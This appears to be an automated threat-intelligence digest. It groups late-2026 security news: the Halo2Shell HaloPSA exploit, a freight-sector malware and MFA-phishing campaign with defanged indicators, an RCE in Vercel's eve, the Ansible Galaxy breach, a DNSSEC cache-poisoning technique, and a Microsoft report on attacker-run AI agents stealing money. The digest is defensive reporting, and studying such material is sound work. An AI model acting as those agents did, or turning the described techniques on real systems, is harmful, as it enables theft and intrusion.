Home Blog Public "Halo2Shell" Exploit Gives Unauthenticated Attackers SYSTEM Access on HaloPSA Servers Published: December 27, 2026 Public "Halo2Shell" Exploit Gives Unauthenticated Attackers SYSTEM Access on HaloPSA Servers By: Ben Bernstein On This Page Table of Contents Contents Background Summarize with AI Summarize ChatGPT Claude Perplexity Google AI Key Takeaways On December 27, 2026, at about 20:35 UTC, an independent researcher released a working, unauthenticated exploit chain for HaloPSA, dubbed "Halo2Shell." The researcher rates it 9.8 (critical) against HaloPSA 2.250.112; no CVE has been assigned yet. Why it matters: HaloPSA stores sensitive client information, billing details, and credentials for the tools it connects to, such as Microsoft 365, payment systems, and remote monitoring and management (RMM) platforms. The platform can also send emails to every client from a trusted address. One compromised server in a managed service provider (MSP) could give an attacker a path into downstream client environments. After taking down all clients as precaution, Halo announced on December 28, 2026 at 00:03 UTC that the original vulnerability has been patched with a validated fix. On December 28 at 6:25 UTC, Halo said it had patched all hosted instances (including trials and non-production instances) and brought all instances back online; files are available for self-hosted customers that include the fixes. As of December 28, Huntress started to observe limited exploitation stemming from this vulnerability targeting one organization. We have identified about 56 likely HaloPSA servers running the Huntress agent and notified potentially affected partners. Acknowledgements : Special thanks to Rich Mozeleski, Sharon Martin, Josh Springthorpe, Jamie Levy, and Susannah Matt for their contributions to this investigation and write-up. Background On December 27, 2026, an independent researcher publicly disclosed an exploit chain for HaloPSA, dubbed "Halo2Shell," and published working proof-of-concept (POC) code on GitHub. HaloPSA is a ticketing and professional services automation (PSA) platform that managed service providers (MSPs) and internal IT teams use to run their service desks, billing, and client communications. Unlike a remote monitoring and management (RMM) tool, it doesn't push scripts to endpoints directly, but it integrates with nearly everything an IT team runs and stores the credentials those integrations need. At 21:39 UTC, Halo posted an incident notice confirming a "zero day vulnerability" in the /api/tickets endpoint. It applied Web Application Firewall (WAF) rules across its hosted platform and offered on-premises customers four WAF rules of their own (see mitigation guidance below). In a later comment on r/msp , a Halo representative went further, stating that on-premises customers should take HaloPSA down until further notice while a fix is developed. At 22:37 UTC, Halo announced that they had taken all clients offline as a precaution, stating they were working on a patch. An additional update at 23:56 UTC stated that they are investigating additional findings published by the researcher regarding potential vulnerabilities. On December 28 at 00:03 UTC, Halo announced they had found and patched the original vulnerability with a validated fix, though they were keeping clients offline as they continued to assess the impact. This exploit was publicized by the same researcher who disclosed the "Able2Shell" exploit chains for N-able N-central in November 2026, which led N-able to take its hosted N-central environment offline and ship several hotfixes. Two public, unauthenticated exploit chains for core MSP platforms in two months are a reminder that the tools MSPs use to manage their clients are high-value targets in their own right. We will update this post as we learn more. Update #2: 12/28 @ 11:20am ET On December 28 at 08:47 UTC, the Huntress SOC started seeing active exploitation of this vulnerability across ou
```

#### Corroborating sources (1)

- **Huntress** (detection_response_operations)
  - Title: Public "Halo2Shell" Exploit Gives Unauthenticated Attackers SYSTEM Access on HaloPSA Servers
  - Published: 2026-12-28T00:00:00+00:00
  - Link: https://www.huntress.com/blog/halo2shell-halopsa
  - Summary: Public exploit code lets an unauthenticated attacker take full control of a self-hosted HaloPSA server, then use the credentials it stores to reach the MSP's clients. On-premises customers should take HaloPSA offline now.

### Cluster 2be89f6355 — score 11

- Title: Cargo Hijack: Three-Pronged Attack on European Logistics
- Source: Cyble (ransomware_ecrime_financial_crime)
- Published: 2026-12-23T04:10:19+00:00
- Link: https://cyble.com/blog/cargo-hijack-attack-on-european-logistics/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: phishing_social_eng
- affected_products: AWS
- content_type: incident_report
- confidence_tier: tier_2_operator

#### Primary article taxonomy
- threat_categories: phishing_social_eng
- affected_products: AWS
- content_type: incident_report
- confidence_tier: tier_2_operator

#### Summary

```
CRIL uncovers an active campaign targeting European freight firms with call-diverting Android spyware, a Windows loader, and live MFA phishing. Executive Summary Cyble Research & Intelligence Labs (CRIL) identified an active campaign targeting the European freight and logistics sector through three parallel attack paths spanning Android, Windows, and the web, all sharing a single operator infrastructure. A logistics-themed website distributed a new build of the CorpMDM Android spyware, a fake fleet-tracking site delivered a Windows payload consistent with PavinLoader, and a cluster of carrier- and registration-themed domains hosted GGOL. This operator-driven phishing console intercepts credentials and multi-factor authentication (MFA) codes in real time. CorpMDM can remotely enable unconditional call forwarding at the carrier level, silently diverting a victim's incoming calls, including voice one-time passcodes and the call-back checks brokers use to verify a carrier, to an attacker-c
```

#### Full body

```
CRIL uncovers an active campaign targeting European freight firms with call-diverting Android spyware, a Windows loader, and live MFA phishing. Executive Summary Cyble Research & Intelligence Labs (CRIL) identified an active campaign targeting the European freight and logistics sector through three parallel attack paths spanning Android, Windows, and the web, all sharing a single operator infrastructure. A logistics-themed website distributed a new build of the CorpMDM Android spyware, a fake fleet-tracking site delivered a Windows payload consistent with PavinLoader, and a cluster of carrier- and registration-themed domains hosted GGOL. This operator-driven phishing console intercepts credentials and multi-factor authentication (MFA) codes in real time. CorpMDM can remotely enable unconditional call forwarding at the carrier level, silently diverting a victim’s incoming calls, including voice one-time passcodes and the call-back checks brokers use to verify a carrier, to an attacker-controlled number, while hiding its icon, surviving reboots and wiping itself on command. PavinLoader runs malicious code inside a Microsoft-signed MSBuild process and loads each follow-on stage directly in memory, using heavy obfuscation and anti-analysis to quietly stage further malware such as stealers or backdoors. Together, they enable a cross-platform operation that can compromise a target’s phone and workstation in parallel, while GGOL harvests the credentials and MFA codes that link the two. Analysis of the exposed GGOL panel, the CorpMDM sample, and the supporting domains revealed shared hosting on a single Amazon Web Services (AWS) server, consistent domain-registration patterns, and Russian and Armenian language artefacts, indicating one actively managed operation. Key Takeaways CRIL identified a fake Google Play page on cargo-portal-europe[.]com impersonating IC Transport , a legitimate freight-exchange app, to distribute a new build of the CorpMDM Android spyware. The new CorpMDM build drops the SMS-stealing code reported earlier. It focuses only on remotely enabling and disabling unconditional call forwarding through USSD codes, while still talking to the same Command and Control (C&C) server, 69.55.61[.]82:3456. The same AWS server (13.63.66[.]26) hosts gps-trucking[.]com, a fake fleet-tracking website that delivers a ZIP archive consistent with PavinLoader . This .NET loader abuses a renamed MSBuild executable and a trojanized PhoneNumbers.dll. Five logistics-themed domains on the same server host GGOL , an operator-driven phishing console that captures credentials and One-Time Passwords (OTPs) in real time and lets the operator steer each victim through SMS, authenticator, phone-number and “Try another way” verification steps. GGOL source code contains Russian user-interface strings, a Russian-format phone-number example and Armenian developer comments. All November domains were still resolving to the AWS host on December 13, 2026, indicating that the campaign remains active. Intel and Attribution In November 2026, CRIL identified a logistics-themed website, cargo-portal-europe[.]com, distributing an Android application disguised as a cargo-exchange app.com, distributing an Android application disguised as a cargo-exchange app. Further investigation revealed a broader campaign targeting the European logistics and transportation sector, combining Android spyware, Windows malware , and an interactive phishing framework. The Android sample was distributed from cargo-portal-europe[.]com/cargo-portal.apk, which resolved to 13.63.66[.]26 and was served over a TLS certificate issued the same day the sample was published (November 23, 2026). The landing page is a convincing replica of a Google Play listing for “IC Transport”, complete with an install button, ratings and app screenshots (Figure 1). The legitimate IC Transport app is the mobile client of the Infocentar freight exchange, which mainly covers transport from Bosnia, Serbia, Cro
```

#### Corroborating sources (1)

- **Cyble** (ransomware_ecrime_financial_crime)
  - Title: Cargo Hijack: Three-Pronged Attack on European Logistics
  - Published: 2026-12-23T04:10:19+00:00
  - Link: https://cyble.com/blog/cargo-hijack-attack-on-european-logistics/
  - Summary: CRIL uncovers an active campaign targeting European freight firms with call-diverting Android spyware, a Windows loader, and live MFA phishing. Executive Summary Cyble Research & Intelligence Labs (CRIL) identified an active campaign targeting the European freight and logistics sector through three parallel attack paths spanning Android, Windows, and the web, all sharing a single operator infrastructure. A logistics-themed website distributed a new build of the CorpMDM Android spyware, a fake fleet-tracking site delivered a Windows payload consistent with PavinLoader, and a cluster of carrier- and registration-themed domains hosted GGOL. This operator-driven phishing console intercepts credentials and multi-factor authentication (MFA) codes in real time. CorpMDM can remotely enable unconditional call forwarding at the carrier level, silently diverting a victim's incoming calls, including voice one-time passcodes and the call-back checks brokers use to verify a carrier, to an attacker-c

### Cluster c14fe43f64 — score 11

- Title: US attack on Cuba gives Kim Jong Un another reason to cling to his nukes
- Source: NK PRO (policy_strategy_geopolitics)
- Published: 2026-12-29T08:19:24+00:00
- Link: https://www.nknews.org/pro/us-attack-on-cuba-gives-kim-jong-un-another-reason-to-cling-to-his-nukes/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: incident_report
- confidence_tier: tier_3_analysis

#### Primary article taxonomy
- content_type: incident_report
- confidence_tier: tier_3_analysis

#### Summary

```
The U.S. airstrikes on Cuba this week have once again demonstrated the Trump administration’s willingness to use military force against adversaries, and could shape how North Korea approaches Washington in the years to come. For Pyongyang, the attack on Cuba’s alleged drone program carries particular significance given its decadeslong ideological ties with Havana and its […] The post US attack on Cuba gives Kim Jong Un another reason to cling to his nukes appeared first on NK PRO .
```

#### Full body

```
The ultimate resources for professionals working on North Korea Analysis US attack on Cuba gives Kim Jong Un another reason to cling to his nukes Strikes on longtime partner could push a wary North Korea to return to talks, but underscore why it won’t disarm Shreyas Reddy December 29, 2026 SHARE COPY LINK FACEBOOK X LINKEDIN MASTODON PRINT Kim Jong Un, with alleged Cuban aerial and undersea drones in the background | Image: KCNA (May 2, 2020) and Department of War via X (Dec. 28, 2026), edited by NK Pro The U.S. airstrikes on Cuba this week have once again demonstrated the Trump administration’s willingness to use military force against adversaries, and could shape how North Korea approaches Washington in the years to come. For Pyongyang, the attack on Cuba’s alleged drone program carries particular significance given its decadeslong ideological ties with Havana and its own longstanding portrayal of the U.S. as an existential threat. But there is little reason to believe that North Korea has provided support for Cuban drone development, and Pyongyang’s prioritization of national interest — not to Read More © Korea Risk Group. All rights reserved. No part of this content may be reproduced, distributed, or used for commercial purposes without prior written permission from Korea Risk Group. LATEST ANALYSIS 01 US attack on Cuba gives Kim Jong Un another reason to cling to his nukes 02 What rising food and fuel prices reveal about the North Korean economy in 2026 03 North Korean leadership shake-up hints at trouble in regional factory push 04 How religious psychology explains the North Korean regime’s staying power 05 One HQ, or two? How split US-ROK commands could shape a war with North Korea 06 What an unusual dissertation reveals about Kim Jong Un’s secret slush fund 07 In China, Kim Jong Un showed he can strengthen ties without sacrificing nukes 08 What a North Korean coast guard could mean for maritime security Similar Articles Cold snap, year-end leader meetings make headlines in North Korean state media North Korean leadership shake-up hints at trouble in regional factory push North Korea razes thousands of homes in push to modernize ‘backward’ coal towns About the Author Shreyas Reddy Shreyas Reddy is the Lead Correspondent at NK News, based in Seoul. He previously worked as a researcher at BBC Monitoring, where his work focused on news and key people and organizations from the Korean Peninsula, Japan, Southeast Asia and the Pacific. Follow him on Twitter. VIEW MORE ARTICLES BY Shreyas Reddy EMAIL Twitter Linkedin Got a news tip? Let us know! Specialist news and analysis, research tools, and unique data sets PLEASE USE A DIFFERENT WEB BROWSER Internet Explorer is not compatible with this website. We instead recommend using Chrome, Edge, Firefox or Safari. Why are we not supporting Internet Explorer? Microsoft ceased supporting IE 10 and older in 2016. In addition, Microsoft cyber-security chief Chris Jackson has been urging users to stop using the browser since February 2019. × × Proposed premium add-on Search inside North Korean state TV KCTV Search would make North Korean television footage searchable by topic, spoken word and individual appearances. Tell us if you would use it. Topic or scene Spoken word Faces Register your interest Your feedback helps us decide whether to build it.
```

#### Corroborating sources (1)

- **NK PRO** (policy_strategy_geopolitics)
  - Title: US attack on Cuba gives Kim Jong Un another reason to cling to his nukes
  - Published: 2026-12-29T08:19:24+00:00
  - Link: https://www.nknews.org/pro/us-attack-on-cuba-gives-kim-jong-un-another-reason-to-cling-to-his-nukes/
  - Summary: The U.S. airstrikes on Cuba this week have once again demonstrated the Trump administration’s willingness to use military force against adversaries, and could shape how North Korea approaches Washington in the years to come. For Pyongyang, the attack on Cuba’s alleged drone program carries particular significance given its decadeslong ideological ties with Havana and its […] The post US attack on Cuba gives Kim Jong Un another reason to cling to his nukes appeared first on NK PRO .

### Cluster cf0a79b1c7 — score 11

- Title: Unauthenticated remote code execution in self-hosted eve, Vercel’s AI agent framework
- Source: Aikido Security (software_supply_chain)
- Published: 2026-12-22T20:47:00+00:00
- Link: https://www.aikido.dev/blog/vercel-eve-rce-vulnerability
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- affected_products: npm
- urgency_signals: no_patch_yet, preauth_unauth
- content_type: news_report
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- affected_products: npm
- urgency_signals: preauth_unauth, no_patch_yet
- content_type: news_report
- confidence_tier: tier_5_chatter

#### Summary

```
Self-hosted eve 0.7.0 to 0.82.0 lets unauthenticated attackers forge workflow messages that can lead to RCE. See who is affected and how to fix it. Category: Vulnerabilities & Threats
```

#### Full body

```
December 22, 2026 Unauthenticated remote code execution in self-hosted eve, Vercel’s AI agent framework Blog Vulnerabilities & Threats Unauthenticated remote code execution in self-hosted eve, Vercel’s AI agent framework Last updated: December 22, 2026 TL;DR Self-hosted eve servers from 0.7.0 through 0.82.0 accept internal workflow messages from anyone who can reach them over the network. Without logging in, an attacker can start any registered workflow and create runs with input they control. If you're running an affected version of eve, upgrade to eve 0.83.0 or later. Aikido users: This vulnerability is covered by AIKIDO-2026-77675. In the attack we confirmed, an attacker-controlled code file must already exist on the server’s disk for the forged messages to trigger code execution in the main process. The vulnerability was fixed in eve 0.83.0 on October 23, 2026. Vercel published an advisory on December 18, following our disclosure. Who's affected You're affected if all three of the following apply: You run eve 0.7.0 through 0.82.0 (check with npm ls eve ). You self-host with eve start using the built-in local Workflow world (the default for self-hosted deployments). /.well-known/workflow/v1/flow is reachable by an attacker, whether over the internet or an internal network, directly on the app port or through a proxy. You're not affected if: You run 0.83.0 or later. You only run eve locally with eve dev . The dev server protects the workflow endpoint with its own secret. You deploy on Vercel, where these internal messages never pass through a public route. Deployments using a different Workflow backend are outside the scope of Vercel’s advisory. If you run eve behind a reverse proxy, check whether it forwards /.well-known/workflow/ . Earlier versions of eve's deployment guide recommended forwarding that path, and Vercel's advisory says deployments set up that way should treat the endpoint as exposed. What to do 1. Upgrade. Run the install and build, then restart: npm install eve@0.83.0 && npm run build . Any version from 0.83.0 on is fixed. Keep workflow queue authentication enabled, as Vercel’s advisory recommends. If you can’t upgrade yet , block external access to /.well-known/workflow/ at your proxy. For nginx: location /.well-known/workflow/ { return 403 ; } Add this rule inside the relevant nginx server block, validate the configuration, and reload nginx. Confirm your legitimate workflows still run. This works only if the proxy is the only way in. eve listens on all interfaces by default, so make sure the app port itself isn’t reachable from untrusted networks. Treat this as a stopgap and upgrade as soon as you can. 2. Verify. From outside the server, send an empty POST to /.well-known/workflow/v1/flow . A 400 means the endpoint is still reachable and unpatched. A 401 or 403 means the upgrade or the proxy block is working. 3. Check for signs of compromise. Review session history in .workflow-data in your project directory for unexpected workflow runs. Finding no unexpected runs does not rule out compromise. If you find suspicious activity, treat the server as compromised and rotate every credential the eve process can reach. What eve is eve is Vercel's framework for AI agents that keep working through restarts. You describe an agent, and eve compiles it into a web server and a durable workflow. "Durable" means the workflow saves its progress, so it can stop and resume without starting over. For example, a support agent can pause while a refund waits for approval, then pick up where it left off once someone approves or rejects it, even if the server restarted in between. To coordinate this, eve sends HTTP messages to its own server at addresses like /.well-known/workflow/v1/flow . How the bug works eve serves /.well-known/workflow/v1/flow on the same network listener as the rest of your app. In affected self-hosted deployments, the handler checked the message’s headers and JSON fields but never verified who sent it. Any
```

#### Corroborating sources (1)

- **Aikido Security** (software_supply_chain)
  - Title: Unauthenticated remote code execution in self-hosted eve, Vercel’s AI agent framework
  - Published: 2026-12-22T20:47:00+00:00
  - Link: https://www.aikido.dev/blog/vercel-eve-rce-vulnerability
  - Summary: Self-hosted eve 0.7.0 to 0.82.0 lets unauthenticated attackers forge workflow messages that can lead to RCE. See who is affected and how to fix it. Category: Vulnerabilities & Threats

### Cluster 9862b7ec73 — score 11

- Title: Ansible Galaxy Compromise: What We Verified Across 1,026 Collection Versions, and How to Check Your Exposure
- Source: StepSecurity (software_supply_chain)
- Published: 2026-12-28T21:39:48+00:00
- Link: https://www.stepsecurity.io/blog/ansible-galaxy-compromise-what-we-verified-how-to-check-exposure
- Fetch status: ok
- Member count: 4
- Corroborating source count: 2
- Strong signals: GitHub

#### Cluster taxonomy (union across members)
- affected_products: AWS, GitHub
- content_type: news_report
- confidence_tier: tier_4_news, tier_5_chatter

#### Primary article taxonomy
- affected_products: AWS, GitHub
- content_type: news_report
- confidence_tier: tier_5_chatter

#### Summary

```
We recovered the Ansible Galaxy attacker's uploads, found they targeted Galaxy credentials and users' GitHub OAuth tokens, and verified 1,026 collection versions. How to check your exposure.
```

#### Full body

```
Back to Blog Threat Intel Ansible Galaxy Compromise: What We Verified Across 1,026 Collection Versions, and How to Check Your Exposure Ansible Galaxy was compromised from 7 December. We recovered the attacker's own uploads, which targeted Galaxy's credentials and its users' GitHub OAuth tokens, verified 1,026 collection versions published in the window, and show how to check your exposure with Harden-Runner. Venkata Gopi Yamparala View LinkedIn December 28, 2026 Share on X Share on X Share on LinkedIn Share on Facebook Follow our RSS feed Table of Contents Loading nav... On 28 December 2026, the Ansible community confirmed a security incident affecting Ansible Galaxy (galaxy.ansible.com), the public registry where most teams download Ansible collections and roles. Galaxy has been offline since 26 December. Containment so far includes taking the site offline, rotating credentials and invalidating all Galaxy sessions. Public reporting says attack activity began on 7 December and that the attacker obtained AWS access keys and administrative credentials. Whether any collection was modified has not been established. We also reconstructed how the attacker got in. A public mirror kept the attacker's own uploads from 7 December. They show code built to run inside Galaxy's import worker during upload, refined over eleven minutes, and aimed at Galaxy's cloud and cluster credentials, its database, and the GitHub OAuth tokens of Galaxy users . Whether a collection was modified is the question our customers asked us: did anything we downloaded from Galaxy change? Galaxy is offline, so it cannot be asked. We answered it as far as public evidence allows, by recovering what Galaxy published during the window and checking it against the maintainers' own source code, against independent mirrors, and by running it under Harden-Runner. Ansible community forum post confirming the Galaxy security incident, updated 14:20 UTC on 28 December 2026 What we found so far: We recovered 1,026 collection versions that Galaxy published between 7 and 26 December. Every one was checked: 374 match their git release tag file for file, and the other 652 were compared with their previous version and every change was reviewed. We found no malicious change to any collection a user would install. We reviewed about 700 dependency and metadata changes in those versions ( MANIFEST.json dependencies, requirements.txt , bindep.txt , meta/runtime.yml redirects). None adds a dependency on an unknown or newly created namespace. For 150 popular collections , we compared two independent public Galaxy mirrors. 487 versions match byte for byte , including older releases that a silent in-place swap would target. The three mismatches were reviewed and are not malicious. When Galaxy replaced the archive of an already-published version during the window, we traced the replacements we could recover back to the publishers' own re-uploads . We ran the collections shipped in the official Ansible container images under Harden-Runner . They made no unexpected network calls and created no persistence. This is not an all-clear. It covers what public mirrors preserved. Some things only Red Hat can answer; they are listed under What remains unknown, near the end of this post. Action Required Do not re-download from Galaxy when it returns until Red Hat publishes which versions, if any, were affected. Keep using the copies you already have. Find what you downloaded since 7 December. That includes re-downloads of old pinned versions and every run of an ephemeral CI runner. Harden-Runner users can see this per job (steps below). Preserve evidence. Keep CI caches, Artifactory or Nexus remotes and private Automation Hub caches that synced from Galaxy. Do not purge or re-sync them yet. Revoke the "Ansible Galaxy" GitHub OAuth app under GitHub Settings, Applications, Authorized OAuth Apps, if you ever logged in to Galaxy with GitHub, and rotate Galaxy API tokens used for publishing. TL;DR for defender
```

#### Corroborating sources (2)

- **StepSecurity** (software_supply_chain)
  - Title: Ansible Galaxy Compromise: What We Verified Across 1,026 Collection Versions, and How to Check Your Exposure
  - Published: 2026-12-28T21:39:48+00:00
  - Link: https://www.stepsecurity.io/blog/ansible-galaxy-compromise-what-we-verified-how-to-check-exposure
  - Summary: We recovered the Ansible Galaxy attacker's uploads, found they targeted Galaxy credentials and users' GitHub OAuth tokens, and verified 1,026 collection versions. How to check your exposure.
- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Hackers Breached Ansible Galaxy and Planted Code Targeting Users’ GitHub OAuth Tokens
  - Published: 2026-12-29T03:17:05+00:00
  - Link: https://thehackernews.com/2026/12/hackers-breached-ansible-galaxy-and.html
  - Summary: Attackers compromised Ansible Galaxy, the public registry where teams download shared Ansible automation code, and uploaded collections built to run on its servers and steal credentials, security company StepSecurity said yesterday. The last of the uploads queries Galaxy's database for users' GitHub OAuth tokens, the access keys created when someone signs in to Galaxy with a GitHub account.

### Cluster e30773a76a — score 10

- Title: Behind the prompts: What agentic attackers’ own conversations reveal
- Source: Microsoft Threat Intelligence (threat_research_primary)
- Published: 2026-12-23T22:22:29+00:00
- Link: https://www.microsoft.com/en-us/security/blog/2026/12/23/behind-the-prompts-what-agentic-attackers-own-conversations-reveal/
- Fetch status: ok
- Member count: 2
- Corroborating source count: 2
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- affected_industries: financial_services
- affected_products: Microsoft Defender
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- affected_industries: financial_services
- affected_products: Microsoft Defender
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
AI-powered attacks are getting cheaper, but they're not always going according to plan. Recovered conversations between attackers and their AI agents reveal what happens behind the scenes. The post Behind the prompts: What agentic attackers’ own conversations reveal appeared first on Microsoft Security Blog .
```

#### Full body

```
Share Link copied to clipboard! Tags AOF ARTEX CyberStrike DeepSeek Frontier AI models Threats intelligence AI threats Cyberattacker techniques, tools, and infrastructure Cybercrime Threat actors Content types Research Products and services Cloud Security Microsoft Defender Microsoft Defender XDR Microsoft Perception Topics Actionable threat insights AI and agents Threat intelligence In previous publications, Microsoft Security Research highlighted how misconfigurations can inadvertently expose sensitive data to the internet. Threat actors are no exception; we observed them leaving their Agentic Offensive Framework (AOF) instances and file directories publicly accessible. In this blog, we cover the conversations analyzed from these exposed instances and directories. We have identified hundreds of open attacker-controlled servers hosting AOFs. We examined their work files, configurations, and conversations with AI agents, giving a rare firsthand look at how attackers operate, what they’re targeting, and how they’re using AI. In one prominent case, we’ve observed misalignment between a threat actor and their agent: Using CyberStrikeAI, the threat actor directed the agent to be “100%” certain they could quietly steal money from a target. After instructing the agent to steal the money, the agent reported that it had emptied a merchant’s wallet. Then it asked whether to put the money back. The human operator’s reply, translated from Chinese: “Return it first. Who told you to move it all at once? Couldn’t you have tested with a small amount? The merchant is going to notice.” “I’ve returned it." This exposes confusion between the agent and the human operator over what “100% certainty” means. For the human operator, they were talking about certainty. For the agent , it was about whether or not it could steal the entire balance. In another prominent case, we estimate that an attacker, using CyberStrikeAI, incurred just $30 in inference costs over five days while targeting financial institutions around the world. When attacks are this inexpensive, attackers can scale up and afford to fail repeatedly. Defenders, meanwhile, have to cover every asset, identity, and alert. Matching security tasks to the right models can help defenders scale their operations while managing costs. Across the conversations, configurations, and working files we analyzed, four patterns emerged: Agent coordination and autonomy: Attackers delegate tasks and operational decisions to teams of AI agents. Misalignment between attackers and agents: AI agents can misunderstand instructions, fabricate results, and fail to deliver the outcomes their operators expect. Cost efficiency: Attackers deliberately manage token consumption and model usage to reduce the cost of their operations. Exposed infrastructure and data: The material attackers and their agents leave behind provides insight into their objectives, operations, and potential impact. As Satya Nadella noted this week , AI has changed the physics of cyber, lowering the bar for what a single attacker with an AI agent can do. In the rest of this blog, we examine the interactions between attackers and their agents to better understand their objectives, decision-making, and the economics of their operations. Inside the operations of an agentic attack Conversations recovered from hundreds of exposed attacker-controlled servers reveal how operators assign objectives, how agents coordinated their work, and how decisions were made throughout an operation. How attackers coordinate teams of AI agents In one DeepSeek Harness (DSH) session, the recovered logs show a back and forth between the human operator and the agents, with agents taking significant independent action. The attacker was attempting to break into and escalate privileges on what the agents described as a grey market platform offering services such as completing online coursework and ghost-writing academic papers for students. Translated from Chinese, the motiv
```

#### Corroborating sources (2)

- **Microsoft Threat Intelligence** (threat_research_primary)
  - Title: Behind the prompts: What agentic attackers’ own conversations reveal
  - Published: 2026-12-23T22:22:29+00:00
  - Link: https://www.microsoft.com/en-us/security/blog/2026/12/23/behind-the-prompts-what-agentic-attackers-own-conversations-reveal/
  - Summary: AI-powered attacks are getting cheaper, but they're not always going according to plan. Recovered conversations between attackers and their AI agents reveal what happens behind the scenes. The post Behind the prompts: What agentic attackers’ own conversations reveal appeared first on Microsoft Security Blog .
- **Microsoft Security Blog** (threat_research_primary)
  - Title: Behind the prompts: What agentic attackers’ own conversations reveal
  - Published: 2026-12-23T22:22:29+00:00
  - Link: https://www.microsoft.com/en-us/security/blog/2026/12/23/behind-the-prompts-what-agentic-attackers-own-conversations-reveal/
  - Summary: AI-powered attacks are getting cheaper, but they're not always going according to plan. Recovered conversations between attackers and their AI agents reveal what happens behind the scenes. The post Behind the prompts: What agentic attackers’ own conversations reveal appeared first on Microsoft Security Blog .

### Cluster 3d5b24817f — score 10

- Title: A Valid Signature in the Wrong Zone: DNSSEC Insights From ACM CCS 2026, DNS-OARC 47 and IETF 127
- Source: Unit 42 (threat_research_primary)
- Published: 2026-12-22T23:00:48+00:00
- Link: https://unit42.paloaltonetworks.com/dnssec-insights-acm-ccs-2026/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- affected_industries: education
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- affected_industries: education
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Analyzing DNSSEC RFCs together reveals hidden cache flaws that let attackers forge validated DNS answers, prompting fixes across major resolvers. The post A Valid Signature in the Wrong Zone: DNSSEC Insights From ACM CCS 2026, DNS-OARC 47 and IETF 127 appeared first on Unit 42 .
```

#### Full body

```
Threat Research Center Insights Conference Conference A Valid Signature in the Wrong Zone: DNSSEC Insights From ACM CCS 2026, DNS-OARC 47 and IETF 127 6 min read Related Products Advanced DNS Security Cloud-Delivered Security Services By: Qifan Zhang Daiping Liu Published: December 22, 2026 Categories: Conference Insights Tags: DNS DNS cache poisoning Vulnerabilities Share With contributions from Zilin Shen, Imtiaz Karim, Elisa Bertino and Zhou Li. Security Gaps Between DNSSEC RFCs The Domain Name System (DNS) Security Extensions (collectively DNSSEC) let a validating resolver check an answer’s signatures and set the authenticated data (AD) bit, which clients rely on. No single document defines that check. A resolver combines rules from many Requests for Comments (RFCs), while prior formal models analyzed these RFCs in isolation. Our paper, “ Mind the Gap: Cross-RFC Formal Analysis Exposes DNSSEC’s Hidden Vulnerabilities ,” models 10 DNSSEC RFCs together and shows that DNSSEC’s protections can hold within each RFC yet fail where the RFCs meet in the resolver cache. In the main flaw, the registrant of a signed child zone makes vulnerable resolvers return forged answers for nonexistent names in its parent zone, with the AD bit set. We presented the work to the three groups that can act on it in November 2026 and will continue to present throughout 2027. Security researchers at ACM CCS 2026 (November 2026) DNS operators and developers at DNS-OARC 47 (November 2026) The standards community that maintains the RFCs at IETF 127 (Nov 2026 - early 2027) Findings From Modeling DNSSEC RFCs Together A Formal Model Spanning 10 DNSSEC RFCs Unit 42 conducted this research with Purdue University, University of Texas at Dallas and UC Irvine. After surveying 41 DNSSEC-related RFCs, we modeled 10 in the SAPIC+ protocol language and checked 23 security properties with the Tamarin and ProVerif verifiers. The model tracks freshness and validation state in the cache, where the RFCs in Figure 1 meet. Figure 1. DNSSEC RFCs whose rules meet in the resolver cache. Seventeen properties hold under the modeled assumptions. Of the six that fail, three reproduce known attacks and three are new flaws. One is against integrity and two are against availability. Cross-Zone Wildcard Cache Poisoning A wildcard such as *.example. answers for nonexistent names, and its RRSIG signature carries a Labels field from which a validator rebuilds the wildcard name. RFC 4034 §3.1.3 bounds Labels only from above and RFC 4035 §5.3.2 rebuilds the name without checking that it stays inside the signer’s zone. RFC 8198 then lets resolvers answer from cached wildcards and from NSEC records, which mark gaps between existing names. In our testbed, an attacker who controls the signed child zone attacker.test. under test. needs three queries, shown in Figure 2: Q1 poisons the cache: The attacker answers www.attacker.test. with 6.6.6.6, signed by attacker.test. with Labels set to 1 and the resolver caches it as the Secure parent wildcard *.test. Q2 caches a genuine proof: A query for a nonexistent sibling returns the parent’s signed NSEC record from attacker.test. to zz.test. , which covers nope.test. Q3 forges the answer: The resolver answers nope.test. from its cache with 6.6.6.6 and the AD bit set Figure 2. Cross-zone wildcard cache poisoning in three queries. The attack needs no on-path position, key compromise or misconfiguration. Besides the signed child zone, it needs only a parent NSEC record covering the target name and a resolver with aggressive synthesis, which all four affected resolvers enable by default. Existing parent records stay intact. Affected Resolvers and Exposure Resolver Tested version Outcome Fixed release BIND 9.20.22 Forged answer with AD=1 9.20.26 and 9.21.24 Knot Resolver 6.2.0 Forged answer with AD=1 6.4.1 PowerDNS Recursor 5.4.0 Forged answer with AD=1 5.2.12, 5.3.9 and 5.4.4 Unbound 1.24.2 SERVFAIL , or forged answer with AD=0 in a DS variant 1.25.2 Techn
```

#### Corroborating sources (1)

- **Unit 42** (threat_research_primary)
  - Title: A Valid Signature in the Wrong Zone: DNSSEC Insights From ACM CCS 2026, DNS-OARC 47 and IETF 127
  - Published: 2026-12-22T23:00:48+00:00
  - Link: https://unit42.paloaltonetworks.com/dnssec-insights-acm-ccs-2026/
  - Summary: Analyzing DNSSEC RFCs together reveals hidden cache flaws that let attackers forge validated DNS answers, prompting fixes across major resolvers. The post A Valid Signature in the Wrong Zone: DNSSEC Insights From ACM CCS 2026, DNS-OARC 47 and IETF 127 appeared first on Unit 42 .

### Cluster 6a17166b4b — score 10

- Title: EU Plenary Debate on AdFection
- Source: Citizen Lab (threat_research_primary)
- Published: 2026-12-22T19:29:21+00:00
- Link: https://citizenlab.ca/eu-plenary-debate-on-adfection/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
